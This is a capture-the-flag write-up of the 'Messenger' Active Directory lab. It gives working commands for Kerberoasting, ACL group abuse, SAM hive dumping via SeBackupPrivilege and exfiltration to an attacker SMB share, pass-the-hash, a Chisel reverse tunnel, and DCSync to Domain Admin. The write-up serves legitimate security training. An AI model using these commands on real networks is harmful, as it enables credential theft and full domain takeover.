---
title: "Messenger"
description: "Assumed-breach AD: Kerberoasting → ACL group abuse → SeBackupPrivilege → PtH → Chisel-tunneled chat app → WriteDacl DCSync to Domain Admin."
date: 2026-11-12
platform: "Windows"
category_label: "Active Directory"
difficulty: "Hard"
lab: "HackSmarter"
tags: [active-directory, kerberoasting, sebackupprivilege, pass-the-hash, chisel, dcsync, writedacl]
---

## Executive Summary

- Starting creds for `kyoma` (`sern.local`) → LDAP/SMB user enum → Kerberoasting `svc_backup` → offline crack with John.
- BloodHound ACL abuse (`AddSelf` to `File Management` group) → read/write on `DEV` and `HR` shares on `FILESRV01` → plaintext `nae` password in `ipython_notebook_config.py`.
- Spray `nae` → Evil-WinRM on `FILESRV01` → `runascs.exe` as `svc_backup` → `SeBackupPrivilege` (`reg save` of `SAM`/`SYSTEM`) → local SAM dump → `moeka` NT hash.
- Pass-the-hash to `MSGSRV01` as `moeka` → `reminders.xls` creds + internal Output Messenger web app on `14123/TCP` (Chisel tunnel) → `braun` creds in `#Helpdesk` chat.
- BloodHound `WriteDacl` on the domain root (`DC=sern,DC=local`) → `impacket-dacledit` DCSync rights → `impacket-secretsdump` → `impacket-psexec` `NT AUTHORITY\SYSTEM` on `DC01` (`root.txt`).

## Setup

An **assumed-breach** lab. Starting credentials:

```txt
Username: kyoma
Password: FutureGadget17
```

![Messenger lab — three hosts and starting creds]({{ '/assets/img/messenger/01-setup.png' | relative_url }})
*The lab: `DC01`, `FILESRV01`, `MSGSRV01` in `sern.local`, with the assumed-breach `kyoma` credentials.*

## Enumeration

Standard sweep: Nmap, add FQDNs to the hosts file, enumerate SMB shares with the given creds across all three hosts — `MSGSRV01` (10.1.230.34), `FILESRV01` (10.1.129.36), `DC01` (10.1.170.160).

```bash
nxc smb 10.1.170.160 --generate-hosts-file host-dc01
nxc smb 10.1.170.160 -u kyoma -p FutureGadget17 --shares
```

On the DC we had read on `IPC$`, `NETLOGON`, and `SYSVOL`. Checked SYSVOL for GPP passwords (none) and built a user list:

```bash
nxc smb 10.1.170.160 -u kyoma -p FutureGadget17 -M gpp_password
nxc smb 10.1.170.160 -u kyoma -p FutureGadget17 --users
```

## Access as `svc_backup`

No AS-REP-roastable users, but Kerberoasting found `svc_backup`:

```bash
nxc ldap 10.1.170.160 -u kyoma -p FutureGadget17 --asreproast .
nxc ldap 10.1.170.160 -u kyoma -p FutureGadget17 --kerberoasting .
```

Cracked the TGS with John and sprayed it — interesting share permissions on `FILESRV01`, nothing immediately actionable yet.

## Access as `nae`

BloodHound showed `svc_backup` can `AddSelf` to the **File Management** group:

```bash
net rpc group addmem "File Management" "svc_backup" -U "sern.local"/"svc_backup"%'[redacted]' -S "sern.local"
```

As a group member, `DEV` and `HR` shares on `FILESRV01` became read/write. Downloaded everything with `impacket-smbclient` and grepped for passwords — a cleartext value sat in `ipython_notebook_config.py`:

<details markdown="1">
<summary>ipython_notebook_config.py (trimmed)</summary>

```py
c = get_config()
from IPython.lib import passwd
password = "[redacted]"
c.NotebookApp.password = passwd(password)
```

No username was attached, so the password was sprayed across all users/IPs.
</details>

The password belonged to `nae`, valid everywhere, with a WinRM hit on `FILESRV01`. Shell via `evil-winrm`; standard privesc enumeration (`whoami /priv`, `/all`, `tree \Users`).

## Access as `braun`

winPEAS/PowerUp turned up nothing exciting, but a `svc_backup` profile existed under `\Users`, so use `RunasCS.exe` to get a session as `svc_backup`:

```bash
./runascs.exe svc_backup '[redacted]' -d sern.local -r 10.200.119.255:3389 cmd.exe --bypass-uac
```

`svc_backup` holds **`SeBackupPrivilege`**. Even though it shows `Disabled` in `whoami /priv`, backup-aware tools (`reg save`) enable it at runtime to read `HKLM\SAM` and `HKLM\SYSTEM`:

```bash
# attacker
impacket-smbserver -smb2support test $(pwd) -username test -password test
# victim
net use z: \\<attacker-ip>\test /user:test pass
# copy saved SAM/SYSTEM hives to z:, then:
impacket-secretsdump -sam sam.save -system system.save LOCAL
```

The local SAM dump gave `moeka`'s NT hash. Pass-the-hash gave WinRM on `MSGSRV01`:

```bash
nxc winrm <ips> -u moeka -H '[redacted]'
```

On `moeka`'s desktop, `reminders.xls` held two users' credentials with a "computer and chat" note. `netstat -ano` showed internal services in the `14xxx` range; `\Program Files` had an **Output Messenger Server** directory. A quick lookup identified `14123/TCP` as the web app port. Forward it with Chisel:

```bash
# attacker
chisel server -p 8000 --reverse
# victim
./chisel.exe client <attacker-ip>:8000 R:14123:127.0.0.1:14123
```

Browsing `http://127.0.0.1:14123/` and logging in as `moeka` revealed a `#Helpdesk` chatroom containing `braun`'s credentials. (Valid on SMB, not WinRM.)

![Output Messenger #Helpdesk chat leaking braun's password]({{ '/assets/img/messenger/02-output-messenger-chat.png' | relative_url }})
*The internal Output Messenger `#Helpdesk` room — `braun`'s password posted in chat (redacted).*

## Access as `administrator` (WriteDacl → DCSync)

BloodHound showed `braun` holds **`WriteDacl` on the domain root object** (`DC=sern,DC=local`) — not the DC computer. Grant DCSync rights, then replicate:

![BloodHound: braun WriteDacl on the domain object]({{ '/assets/img/messenger/03-bloodhound-writedacl.png' | relative_url }})
*`braun` → `WriteDacl` → `SERN.LOCAL` domain object: the one edge that unlocks DCSync.*

```bash
impacket-dacledit -action 'write' -rights 'DCSync' -principal 'braun' \
  -target-dn 'DC=sern,DC=local' 'sern.local'/'braun':'[redacted]'
impacket-secretsdump 'sern.local'/'braun':'[redacted]'@'10.1.170.160'
impacket-psexec 'sern.local'/'administrator'@'10.1.170.160' -hashes :'[redacted]'
```

`NT AUTHORITY\SYSTEM` on `DC01`, `root.txt` on the Administrator desktop. **Domain Admin.**

## Takeaways

- `AddSelf`/group-write ACLs quietly hand you new share access — always re-enumerate after each hop.
- `SeBackupPrivilege` reads protected hives even when it shows as *Disabled*.
- Internal-only web apps are worth tunneling; chat/helpdesk systems love to leak credentials.
- `WriteDacl` on the domain object is a one-command path to DCSync and full compromise.
